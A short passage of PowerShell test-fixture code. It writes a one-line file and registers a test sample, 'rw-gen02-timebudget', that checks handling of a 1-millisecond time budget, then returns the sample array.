    $p = Write-PcgTestText -Path (Join-Path $Dir 'slow.txt') -Text ('x' + $nl)
    $s.Add((New-PcgRwSample 'rw-gen02-timebudget' $p 'F-GEN-02' 'unknown' @{ TimeBudgetMs = 1 }))

    return , $s.ToArray()
}
